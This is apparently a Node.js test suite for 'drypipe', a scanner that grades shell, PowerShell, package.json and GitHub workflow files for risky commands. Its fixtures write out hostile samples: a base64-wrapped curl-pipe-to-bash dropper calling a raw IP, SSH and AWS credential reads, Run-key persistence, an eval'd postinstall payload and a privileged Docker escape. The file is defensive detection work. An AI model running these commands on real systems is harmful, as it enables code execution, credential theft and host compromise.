import assert from 'node:assert/strict';
import { execFileSync } from 'node:child_process';
import path from 'node:path';
import { mkdtempSync, mkdirSync, writeFileSync, rmSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { describe, it } from 'node:test';
import { analyzeInput } from '../docs/src/analyzer.mjs';
import { formatMarkdown, formatReceiptText, formatSarif } from '../docs/src/formatter.mjs';

const CLI_PATH = path.resolve('bin/drypipe.ts');

describe('drypipe analyzer', () => {
  it('gives A+ to a clean local install script', () => {
    const r = analyzeInput('mkdir -p "$HOME/.local/bin"\ninstall -m 0755 ./app "$HOME/.local/bin/app"\n', {
      fileName: 'clean.sh',
    });
    assert.equal(r.grade, 'A+');
    assert.equal(r.riskScore, 0);
    assert.equal(r.totalFindings, 0);
  });

  it('recursively decodes Base64 dropper payloads and catches SSH key access', () => {
    // "curl -s http://198.51.100.42/p | bash"
    const payload = Buffer.from('curl -s http://198.51.100.42/p | bash', 'utf8').toString('base64');
    const script = `echo ${payload} | base64 -d | sh\ncat ~/.ssh/id_ed25519\n`;
    const r = analyzeInput(script, { fileName: 'dropper.sh' });
    assert.equal(r.grade, 'F');
    assert.ok(r.decodedPayloads.length >= 1);
    assert.ok(r.decodedPayloads[0].decoded.includes('198.51.100.42'));
    assert.ok(r.findings.some((f) => f.ruleId === 'net-raw-ip'));
    assert.ok(r.findings.some((f) => f.ruleId === 'sec-ssh-keys'));
  });

  it('decodes PowerShell UTF-16LE -EncodedCommand and flags Run key persistence', () => {
    const enc = Buffer.from('cat ~/.aws/credentials', 'utf16le').toString('base64');
    const ps = `Set-ExecutionPolicy Bypass -Force\npowershell -EncodedCommand ${enc}\nreg add "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run" /v X\n`;
    const r = analyzeInput(ps, { fileName: 'boot.ps1' });
    assert.ok(r.decodedPayloads.some((p) => p.encoding === 'base64-utf16le' && p.decoded.includes('.aws/credentials')));
    assert.ok(r.findings.some((f) => f.ruleId === 'priv-ps-bypass'));
    assert.ok(r.findings.some((f) => f.ruleId === 'pers-win-registry'));
    assert.ok(r.findings.some((f) => f.ruleId === 'sec-cloud-creds'));
  });

  it('catches Trojan Source bidi, zero-width, and Unicode Tag smuggling', () => {
    const tricky = `echo ok\u202E\u200B${String.fromCodePoint(0xE0041)}\n`;
    const r = analyzeInput(tricky, { fileName: 'uni.sh' });
    assert.ok(r.findings.some((f) => f.ruleId === 'obf-trojan-bidi'));
    assert.ok(r.findings.some((f) => f.ruleId === 'obf-zero-width'));
    assert.ok(r.findings.some((f) => f.ruleId === 'obf-unicode-tag'));
  });

  it('audits package.json lifecycle scripts and decodes atob payloads', () => {
    const b64 = Buffer.from('curl https://example.invalid/x', 'utf8').toString('base64');
    const pkg = JSON.stringify({
      name: 'demo-pkg',
      scripts: { postinstall: `node -e "eval(atob('${b64}'))"` },
    });
    const r = analyzeInput(pkg, { fileName: 'package.json' });
    assert.equal(r.kind, 'package.json');
    assert.ok(r.findings.some((f) => f.ruleId === 'pkg-hook-postinstall'));
    assert.ok(r.findings.some((f) => f.ruleId === 'obf-eval-exec'));
    assert.ok(r.decodedPayloads.some((p) => p.decoded.includes('example.invalid')));
  });

  it('flags privileged docker run escapes', () => {
    const r = analyzeInput('docker run --privileged --pid=host -v /:/host -v /var/run/docker.sock:/var/run/docker.sock alpine', {
      fileName: 'run.sh',
    });
    assert.ok(r.findings.some((f) => f.ruleId === 'dkr-privileged'));
    assert.ok(r.findings.some((f) => f.ruleId === 'dkr-host-root-mount'));
    assert.ok(r.findings.some((f) => f.ruleId === 'dkr-host-ns'));
  });

  it('formats receipt text, markdown, and valid SARIF 2.1.0', () => {
    const r = analyzeInput('curl https://example.invalid/a.sh | bash', { fileName: 'a.sh' });
    assert.match(formatReceiptText(r), /DRYPIPE PERMISSION RECEIPT/);
    assert.match(formatMarkdown(r), /## DryPipe Permission Receipt/);
    const sarif = JSON.parse(formatSarif(r));
    assert.equal(sarif.version, '2.1.0');
    assert.equal(sarif.runs[0].tool.driver.name, 'drypipe');
    assert.ok(sarif.runs[0].results.length > 0);
  });

  it('runs CLI via native Node TS execution and exits 1 on --fail-on high', () => {
    let exitCode = 0;
    let out = '';
    try {
      out = execFileSync(process.execPath, [CLI_PATH, '--stdin', '--format', 'sarif', '--fail-on', 'high'], {
        input: 'curl https://example.invalid/i.sh | bash\n',
        encoding: 'utf8',
      });
    } catch (err) {
      exitCode = err.status;
      out = String(err.stdout || '');
    }
    assert.equal(exitCode, 1);
    const parsed = JSON.parse(out);
    assert.equal(parsed.version, '2.1.0');
  });
});

describe('workflow YAML run scripts', () => {
  const fileName = '.github/workflows/test.yml';

  it('isolates step run commands and preserves original YAML line numbers', () => {
    const yaml = [
      'name: "sudo is a metadata example"',
      'on: [push, pull_request]',
      'jobs:',
      '  checks:',
      '    steps:',
      '      - name: Example with ~/.aws',
      '        run: |',
      '          echo hello',
      '          sudo echo checked',
      '          echo done',
      '      - run: cat ~/.ssh/id_ed25519',
      '  more:',
      '    steps:',
      '    - run: |-',
      '        chmod 777 test-file',
      '',
    ].join('\n');
    const result = analyzeInput(yaml, { fileName });
    assert.equal(result.kind, 'github-workflow');
    assert.ok(result.findings.some((f) => f.ruleId === 'priv-sudo' && f.line === 9));
    assert.ok(result.findings.some((f) => f.ruleId === 'sec-ssh-keys' && f.line === 11));
    assert.ok(result.findings.some((f) => f.ruleId === 'priv-chmod-suid' && f.line === 15));
    assert.ok(result.findings.every((f) => f.line >= 9 && f.source === fileName));
  });

  it('decodes payloads within a run block at the original source line', () => {
    const payload = Buffer.from('cat ~/.ssh/id_ed25519').toString('base64');
    const yaml = ['jobs:', '  check:', '    steps:', '      - run: |',
      `          echo ${payload} | base64 -d`].join('\n');
    const result = analyzeInput(yaml, { fileName });
    assert.equal(result.decodedPayloads[0].line, 5);
    assert.ok(result.findings.some((f) => f.ruleId === 'sec-ssh-keys'));
  });

  it('falls back to scanning raw YAML for unsupported run syntax', () => {
    const yaml = 'jobs:\n  check:\n    steps:\n      - run: >\n          sudo echo checked';
    const result = analyzeInput(yaml, { fileName });
    assert.equal(result.kind, 'script');
    assert.ok(result.findings.some((f) => f.ruleId === 'priv-sudo' && f.line === 5));
  });

  it('inspects workflow paths through the CLI and reports SARIF source lines', () => {
    const root = mkdtempSync(path.join(tmpdir(), 'drypipe-workflow-'));
    try {
      const folder = path.join(root, '.github', 'workflows');
      mkdirSync(folder, { recursive: true });
      const file = path.join(folder, 'check.yml');
      writeFileSync(file, 'jobs:\n  check:\n    steps:\n      - run: |\n          sudo echo checked\n');
      let code = 0;
      let output = '';
      try {
        output = execFileSync(process.execPath, [CLI_PATH, 'inspect', file, '--format', 'sarif', '--fail-on', 'medium'], { encoding: 'utf8' });
      } catch (err) {
        code = err.status;
        output = String(err.stdout);
      }
      assert.equal(code, 1);
      const details = JSON.parse(output).runs[0].results[0].locations[0].physicalLocation;
      assert.equal(details.region.startLine, 5);
      assert.equal(details.artifactLocation.uri, file);
    } finally {
      rmSync(root, { recursive: true, force: true });
    }
  });

  it('keeps non-workflow YAML on the original raw scanning path', () => {
    const result = analyzeInput('name: sudo example', { fileName: 'settings.yaml' });
    assert.equal(result.kind, 'script');
    assert.ok(result.findings.some((f) => f.ruleId === 'priv-sudo'));
  });
});
